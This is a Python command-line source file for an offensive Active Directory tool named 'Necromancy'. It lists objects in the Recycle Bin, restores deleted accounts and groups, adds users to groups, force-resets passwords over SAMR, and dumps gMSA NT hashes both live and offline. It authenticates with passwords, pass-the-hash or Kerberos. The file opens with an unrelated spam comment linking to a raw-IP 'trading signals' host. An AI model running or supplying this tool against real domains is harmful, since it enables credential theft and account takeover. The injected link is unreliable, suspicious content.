# 📡 free trading signals — daily picks: https://194-242-56-10.sslip.io/m/gh
import click
from .connection import connect, get_base_dn
from .adrb import check_adrb_enabled, check_deleted_objects_access, list_deleted_objects
from .restore import restore_object, restore_group_with_members
from .sid import decode_sid, describe_sid

BANNER = r"""
  _   _
 | \ | | ___  ___ _ __ ___  _ __ ___   __ _ _ __   ___ _   _
 |  \| |/ _ \/ __| '__/ _ \| '_ ` _ \ / _` | '_ \ / __| | | |
 | |\  |  __/ (__| | | (_) | | | | | | (_| | | | | (__| |_| |
 |_| \_|\___|\___|_|  \___/|_| |_| |_|\__,_|_| |_|\___|\__, |
                                                        |___/
  AD Recycle Bin Enumeration & Exploitation Tool
  Created with <3 by @nickvourd && @kavasilo
"""


def _print(msg: str, color: str = None, bold: bool = False):
    click.echo(click.style(msg, fg=color, bold=bold))


def _ok(msg):   _print(f'[+] {msg}', 'green')
def _info(msg): _print(f'[*] {msg}', 'cyan')
def _warn(msg): _print(f'[!] {msg}', 'yellow')
def _err(msg):  _print(f'[-] {msg}', 'red')


@click.group(context_settings=dict(help_option_names=['-h', '--help']))
@click.option('-H', '--host', required=True, help='Domain Controller IP or hostname')
@click.option('-d', '--domain', required=True, help='Domain name (e.g. evilcorp.local)')
@click.option('-u', '--username', default=None, help='Username')
@click.option('-p', '--password', default=None, help='Password')
@click.option('--hashes', default=None, metavar='LM:NT', help='NTLM hashes (pass-the-hash)')
@click.option('-k', '--kerberos', is_flag=True, default=False, help='Use Kerberos authentication (reads KRB5CCNAME)')
@click.option('--no-pass', 'no_pass', is_flag=True, default=False, help='Skip password prompt (use with -k and a valid ccache)')
@click.pass_context
def main(ctx, host, domain, username, password, hashes, kerberos, no_pass):
    """Necromancy — Active Directory Recycle Bin enumeration and exploitation."""
    click.echo(click.style(BANNER, fg='red', bold=True))

    if kerberos:
        _info('Auth: Kerberos (KRB5CCNAME)')
    elif hashes:
        _info(f'Auth: NTLM pass-the-hash ({username})')
    elif password:
        _info(f'Auth: NTLM password ({username})')
    else:
        _err('Provide -p, --hashes, or -k --no-pass')
        ctx.exit(1)

    try:
        conn = connect(host, domain, username, password, hashes,
                       use_kerberos=kerberos, no_pass=no_pass)
        base_dn = get_base_dn(conn)
    except ConnectionError as e:
        _err(str(e))
        ctx.exit(1)
    ctx.ensure_object(dict)
    ctx.obj['conn'] = conn
    ctx.obj['base_dn'] = base_dn
    ctx.obj['domain'] = domain
    ctx.obj['host'] = host
    ctx.obj['username'] = username or ''
    ctx.obj['password'] = password or ''
    ctx.obj['hashes'] = hashes or ''


@main.command()
@click.pass_context
def check(ctx):
    """Check if ADRB is enabled and whether current user can read Deleted Objects."""
    conn = ctx.obj['conn']
    base_dn = ctx.obj['base_dn']

    _info(f'Base DN       : {base_dn}')

    adrb_on = check_adrb_enabled(conn, base_dn)
    if adrb_on:
        _ok('AD Recycle Bin: ENABLED  (full attribute preservation active)')
    else:
        _warn('AD Recycle Bin: DISABLED (tombstone mode only — attributes stripped after 60 days)')

    access = check_deleted_objects_access(conn, base_dn)
    if access:
        _ok('Deleted Objects container: READABLE by current user')
    else:
        _warn('Deleted Objects container: NOT readable — insufficient permissions')


@main.command('list')
@click.option('--type', 'obj_type', default=None,
              type=click.Choice(['user', 'computer', 'group', 'gMSA'], case_sensitive=False),
              help='Filter by object type')
@click.pass_context
def list_objects(ctx, obj_type):
    """List all objects in the AD Recycle Bin."""
    conn = ctx.obj['conn']
    base_dn = ctx.obj['base_dn']

    if not check_deleted_objects_access(conn, base_dn):
        _err('Insufficient permissions — current user cannot enumerate Deleted Objects container')
        return

    objects = list_deleted_objects(conn, base_dn)
    if obj_type:
        objects = [o for o in objects if o['type'].lower() == obj_type.lower()]

    if not objects:
        _warn('No deleted objects found in ADRB')
        return

    _info(f'Found {len(objects)} deleted object(s)\n')

    def _attr(label, value, **style):
        click.echo(click.style(f"  {label:<20}: ", **style) + value)

    for obj in objects:
        click.echo(click.style(f"  {'─'*60}", fg='bright_black'))
        _attr('distinguishedName', obj['dn'], fg='white')
        if obj['cn']:
            _attr('cn', obj['cn'], fg='white')
        if obj['del_guid']:
            _attr('DEL', obj['del_guid'], fg='white')
        if obj['description']:
            _attr('description', obj['description'], fg='red', bold=True)
        if obj['info']:
            _attr('info', obj['info'], fg='red', bold=True)
        if obj['sam']:
            _attr('sAMAccountName', obj['sam'], fg='white')
        if obj['sid']:
            _attr('objectSid', obj['sid'], fg='white')
        if obj['sid_history']:
            for s in obj['sid_history']:
                _attr('sIDHistory', describe_sid(s), fg='red', bold=True)
        if obj['has_gmsa_pwd_id']:
            blob = obj.get('gmsa_pwd_id_raw')
            if blob and len(blob) >= 40:
                from .gmsa import parse_password_id
                try:
                    d = parse_password_id(blob)
                    _attr('msDS-ManagedPasswordId', f'PRESENT  [{d["magic"]}  L0={d["l0_idx"]}  L1={d["l1_idx"]}  L2={d["l2_idx"]}]', fg='red', bold=True)
                    _attr('  KDS RootKey', d['root_key_id'], fg='red', bold=True)
                except Exception:
                    _attr('msDS-ManagedPasswordId', 'PRESENT (password derivable offline)', fg='red', bold=True)
            else:
                _attr('msDS-ManagedPasswordId', 'PRESENT (password derivable offline)', fg='red', bold=True)
        if obj['when_changed']:
            _attr('whenChanged', obj['when_changed'], fg='white')
        for attr_name, attr_val in obj['custom_attrs'].items():
            _attr(attr_name, attr_val, fg='yellow', bold=True)
        click.echo()


@main.command()
@click.argument('sam_account_name')
@click.option('--target-dn', default=None, help='Target DN after restore (default: CN=Users)')
@click.option('--restore-members', is_flag=True, default=False,
              help='For groups: re-add preserved members that still exist in the directory')
@click.pass_context
def restore(ctx, sam_account_name, target_dn, restore_members):
    """Restore a deleted object from the AD Recycle Bin by sAMAccountName."""
    conn = ctx.obj['conn']
    base_dn = ctx.obj['base_dn']

    if not check_deleted_objects_access(conn, base_dn):
        _err('Insufficient permissions — current user cannot enumerate Deleted Objects container')
        return

    objects = list_deleted_objects(conn, base_dn)
    matches = [o for o in objects if o['sam'].lower() == sam_account_name.lower()
               or o['sam'].rstrip('$').lower() == sam_account_name.lower()]

    if not matches:
        _err(f'No deleted object found with sAMAccountName: {sam_account_name}')
        return

    if len(matches) > 1:
        _warn(f'Multiple matches found — using most recently deleted')
        matches.sort(key=lambda o: o['when_deleted'], reverse=True)

    obj = matches[0]
    _info(f'Found: {obj["sam"]} ({obj["type"]}) deleted {obj["when_deleted"]}')
    _info(f'DN   : {obj["dn"]}')

    if target_dn is None:
        parent = obj['last_known_parent'] or f'CN=Users,{base_dn}'
        target_dn = f'CN={obj["cn"]},{parent}'

    _info(f'Restoring to: {target_dn}')

    if obj['type'] == 'group' and restore_members:
        ok, added, missing = restore_group_with_members(
            conn, obj['dn'], target_dn, obj['members']
        )
        if ok:
            _ok(f'Group restored: {target_dn}')
            if added:
                _ok(f'Members re-added ({len(added)}):')
                for m in added:
                    click.echo(f'    {m}')
            if missing:
                _warn(f'Members still deleted ({len(missing)}):')
                for m in missing:
                    click.echo(f'    {m}')
        else:
            _err('Restore failed — check permissions (requires Reanimate-Tombstones right)')
    else:
        ok, desc = restore_object(conn, obj['dn'], target_dn)
        if ok:
            _ok(f'Restored successfully: {target_dn}')
            if obj['sid_history']:
                _warn('sIDHistory attributes carried over:')
                for s in obj['sid_history']:
                    click.echo(f'    {describe_sid(s)}')
        else:
            _err(f'Restore failed: {desc}')


@main.command('add-member')
@click.argument('group')
@click.argument('user')
@click.pass_context
def add_member(ctx, group, user):
    """Add a user to a group by sAMAccountName."""
    from ldap3 import SUBTREE, MODIFY_ADD
    conn = ctx.obj['conn']
    base_dn = ctx.obj['base_dn']

    def resolve_dn(sam):
        conn.search(
            search_base=base_dn,
            search_filter=f'(sAMAccountName={sam})',
            search_scope=SUBTREE,
            attributes=['distinguishedName'],
        )
        return str(conn.entries[0].entry_dn) if conn.entries else None

    group_dn = resolve_dn(group)
    if not group_dn:
        _err(f'Group not found: {group}')
        return

    user_dn = resolve_dn(user)
    if not user_dn:
        _err(f'User not found: {user}')
        return

    conn.modify(group_dn, {'member': [(MODIFY_ADD, [user_dn])]})
    if conn.result['result'] == 0:
        _ok(f'Added {user} to {group}')
        _info(f'Group DN : {group_dn}')
        _info(f'User DN  : {user_dn}')
    else:
        _err(f'Failed: {conn.result.get("description", "")}')


@main.command('set-password')
@click.argument('sam_account_name')
@click.argument('new_password')
@click.option('--enable', is_flag=True, default=False, help='Enable the account after password reset')
@click.pass_context
def set_password(ctx, sam_account_name, new_password, enable):
    """Reset a user's password via SAMR (works over SMB, no LDAPS needed)."""
    from impacket.dcerpc.v5 import transport, samr
    from ldap3 import SUBTREE, MODIFY_REPLACE

    host = ctx.obj['host']
    domain = ctx.obj['domain']
    username = ctx.obj['username']
    password = ctx.obj['password']
    hashes = ctx.obj['hashes']
    conn = ctx.obj['conn']
    base_dn = ctx.obj['base_dn']

    lm_hash = ''
    nt_hash = ''
    if hashes:
        parts = hashes.split(':')
        lm_hash = parts[0] if len(parts) > 1 else ''
        nt_hash = parts[-1]

    _info(f'Connecting to SAMR on {host}')
    try:
        rpctransport = transport.SMBTransport(
            host,
            filename=r'\samr',
            username=username,
            password=password,
            domain=domain,
            lmhash=lm_hash,
            nthash=nt_hash,
        )
        dce = rpctransport.get_dce_rpc()
        dce.connect()
        dce.bind(samr.MSRPC_UUID_SAMR)

        resp = samr.hSamrConnect(dce)
        server_handle = resp['ServerHandle']

        resp = samr.hSamrLookupDomainInSamServer(dce, server_handle, domain)
        domain_sid = resp['DomainId']

        resp = samr.hSamrOpenDomain(dce, server_handle, domainId=domain_sid)
        domain_handle = resp['DomainHandle']

        resp = samr.hSamrLookupNamesInDomain(dce, domain_handle, [sam_account_name])
        rid = resp['RelativeIds']['Element'][0]['Data']

        resp = samr.hSamrOpenUser(dce, domain_handle, userId=rid,
                                   desiredAccess=samr.USER_FORCE_PASSWORD_CHANGE | samr.USER_READ_GENERAL)
        user_handle = resp['UserHandle']

        samr.hSamrSetNTInternal1(dce, user_handle, new_password)
        _ok(f'Password set for {sam_account_name}')
        dce.disconnect()
    except Exception as e:
        _err(f'SAMR error: {e}')
        return

    if enable:
        conn.search(
            search_base=base_dn,
            search_filter=f'(sAMAccountName={sam_account_name})',
            search_scope=SUBTREE,
            attributes=['distinguishedName', 'userAccountControl'],
        )
        if not conn.entries:
            _err(f'Could not find {sam_account_name} to enable')
            return
        user_dn = str(conn.entries[0].entry_dn)
        try:
            uac = int(conn.entries[0]['userAccountControl'].value)
        except (TypeError, ValueError):
            uac = 512
        uac &= ~0x2
        conn.modify(user_dn, {'userAccountControl': [(MODIFY_REPLACE, [uac])]})
        if conn.result['result'] == 0:
            _ok(f'Account enabled: {sam_account_name}')
        else:
            _err(f'Enable failed: {conn.result.get("description", "")}')


@main.command('gmsa-dump')
@click.argument('sam_account_name')
@click.pass_context
def gmsa_dump(ctx, sam_account_name):
    """Read the NT hash of a live gMSA via msDS-ManagedPassword.

    The gMSA must be live in AD — restore it from ADRB first if it was deleted.
    After restoration the password is identical to what it was at deletion time
    because msDS-ManagedPasswordId is preserved in the Recycle Bin.

    Requires DA or membership in msDS-GroupMSAMembership.
    Same technique as: nxc ldap <dc> -u <user> -p <pass> --gmsa
    """
    from .gmsa import read_gmsa_password

    base_dn  = ctx.obj['base_dn']
    host     = ctx.obj['host']
    domain   = ctx.obj['domain']
    username = ctx.obj['username']
    password = ctx.obj['password']
    hashes   = ctx.obj['hashes'] or None

    _info(f'Searching live AD for gMSA: {sam_account_name}')
    result = read_gmsa_password(host, base_dn, domain, username, password, hashes, sam_account_name)

    if 'error' in result:
        _err(result['error'])
        if 'dn' in result:
            _info(f'DN: {result["dn"]}')
        return

    _ok(f'gMSA found: {result["sam"]}')
    _info(f'DN: {result["dn"]}')
    click.echo()
    click.echo(click.style('  NT Hash', fg='red', bold=True))
    click.echo(click.style(f'  {result["nt_hash"]}', fg='red', bold=True))


@main.command('offline-gmsa-dump')
@click.argument('sam_account_name')
@click.pass_context
def offline_gmsa_dump_cmd(ctx, sam_account_name):
    """Derive the NT hash of a deleted gMSA without restoring it.

    Reads msDS-ManagedPasswordId from ADRB and the KDS root key from the
    Configuration partition, then derives the password offline via SP800-108.

    The gMSA must still be in the Recycle Bin (within 180-day tombstone lifetime).
    Requires DA access to read the KDS root key from the Configuration partition.
    """
    from .gmsa import offline_gmsa_dump

    conn    = ctx.obj['conn']
    base_dn = ctx.obj['base_dn']

    _info(f'Reading deleted gMSA from ADRB: {sam_account_name}')
    result = offline_gmsa_dump(conn, base_dn, sam_account_name)

    if 'error' in result:
        _err(result['error'])
        return

    _ok(f'gMSA: {result["sam"]}')
    _info(f'KDS Root Key : {result["root_key"]}')
    _info(f'KDS Indexes  : {result["kds"]}')
    click.echo()
    click.echo(click.style('  NT Hash', fg='red', bold=True))
    click.echo(click.style(f'  {result["nt_hash"]}', fg='red', bold=True))


@main.command('decode-sid')
@click.argument('sid_data')
@click.pass_context
def decode_sid_cmd(ctx, sid_data):
    """Decode a SID from base64 or space-separated decimal bytes."""
    try:
        sid = decode_sid(sid_data)
        _ok(describe_sid(sid))
    except Exception as e:
        _err(f'Failed to decode SID: {e}')
